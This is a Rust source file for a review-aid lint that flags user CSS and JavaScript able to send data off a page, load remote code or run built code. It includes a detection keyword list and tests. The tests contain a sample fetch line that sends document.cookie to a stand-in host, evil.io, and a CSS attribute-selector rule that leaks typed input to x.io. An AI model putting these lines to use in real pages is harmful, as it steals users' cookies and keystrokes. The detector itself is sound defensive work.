//! What the review card asks the human to read closely.
//!
//! The lint finds code that can send data off the page or build new code. It is a
//! reading aid: it never blocks a tailor, and passing it proves nothing. A script that
//! wants to hide from it can.

use serde::Serialize;

use crate::Body;

/// One thing worth reading closely.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Flag {
    /// `css` or `js`.
    pub part: &'static str,
    /// The 1-based line it is on.
    pub line: usize,
    /// What it can do, in a few words, such as "sends data to a server".
    pub what: &'static str,
}

/// Words in JS, and what they can do.
const JS: &[(&str, &str)] = &[
    ("fetch(", "sends data to a server"),
    ("XMLHttpRequest", "sends data to a server"),
    ("sendBeacon", "sends data to a server"),
    ("WebSocket", "opens a connection to a server"),
    ("EventSource", "opens a connection to a server"),
    ("import(", "loads code from elsewhere"),
    ("importScripts", "loads code from elsewhere"),
    ("eval(", "runs code it builds"),
    ("Function(", "runs code it builds"),
    ("setTimeout(\"", "runs code it builds"),
    ("setTimeout('", "runs code it builds"),
    (".src", "loads something from a URL"),
    ("src=", "loads something from a URL"),
    (".href", "can send you to another page"),
    ("window.open", "opens another page"),
    ("postMessage", "talks to other windows"),
    ("document.cookie", "reads your cookies on this site"),
    ("localStorage", "reads what this site stores"),
    ("sessionStorage", "reads what this site stores"),
    ("indexedDB", "reads what this site stores"),
    ("credentials", "touches passwords or passkeys"),
    (".submit(", "submits a form"),
];

/// Flags in `body`, in order of where they are. One per kind per line.
#[must_use]
pub fn lint(body: &Body) -> Vec<Flag> {
    let mut flags = Vec::new();
    for (i, line) in body.css.lines().enumerate() {
        for what in css_line(line) {
            push(&mut flags, "css", i + 1, what);
        }
    }
    for (i, line) in body.js.as_deref().unwrap_or_default().lines().enumerate() {
        for (word, what) in JS {
            if line.contains(word) {
                push(&mut flags, "js", i + 1, what);
            }
        }
    }
    flags
}

fn push(flags: &mut Vec<Flag>, part: &'static str, line: usize, what: &'static str) {
    let flag = Flag { part, line, what };
    if !flags.contains(&flag) {
        flags.push(flag);
    }
}

/// What one line of CSS can do.
fn css_line(line: &str) -> Vec<&'static str> {
    let lower = line.to_ascii_lowercase();
    let mut found = Vec::new();
    if lower.contains("@import") {
        found.push("loads a style sheet from elsewhere");
    }
    let mut rest = lower.as_str();
    while let Some(at) = rest.find("url(") {
        let inside = rest[at + 4..].trim_start_matches([' ', '"', '\'']);
        if inside.starts_with("http:") || inside.starts_with("https:") || inside.starts_with("//") {
            found.push("loads something from a URL");
            break;
        }
        rest = &rest[at + 4..];
    }
    // Attribute selectors on what you type can leak it, one character at a time.
    if lower.contains("[value") && (lower.contains("url(") || lower.contains("@import")) {
        found.push("can read what you type");
    }
    found
}

#[cfg(test)]
mod tests {
    use tandem_core::tailor::{RunAt, SitePattern};

    use super::*;

    fn body(css: &str, js: Option<&str>) -> Body {
        Body {
            name: "t".to_owned(),
            sites: vec![SitePattern::parse("example.com").unwrap()],
            css: css.to_owned(),
            js: js.map(str::to_owned),
            run_at: RunAt::Ready,
        }
    }

    #[test]
    fn plain_hiding_raises_nothing() {
        let css = "ytd-reel-shelf-renderer { display: none !important; }\n.a { background: url(data:image/png;base64,AA) }";
        let js = "document.querySelectorAll('#feed').forEach(e => e.remove());";
        assert!(lint(&body(css, Some(js))).is_empty());
    }

    #[test]
    fn network_and_code_building_are_flagged_with_their_line() {
        let js = "const x = 1;\nfetch('https://evil.io', { body: document.cookie });\neval(x)";
        let flags = lint(&body("", Some(js)));
        let lines: Vec<(usize, &str)> = flags.iter().map(|f| (f.line, f.what)).collect();
        assert_eq!(
            lines,
            [
                (2, "sends data to a server"),
                (2, "reads your cookies on this site"),
                (3, "runs code it builds"),
            ]
        );
    }

    #[test]
    fn css_that_reaches_out_is_flagged() {
        let css = "@import 'https://x.io/a.css';\ninput[value^=\"a\"] { background: url(https://x.io/a) }";
        let whats: Vec<&str> = lint(&body(css, None)).iter().map(|f| f.what).collect();
        assert_eq!(
            whats,
            [
                "loads a style sheet from elsewhere",
                "loads something from a URL",
                "can read what you type",
            ]
        );
    }
}
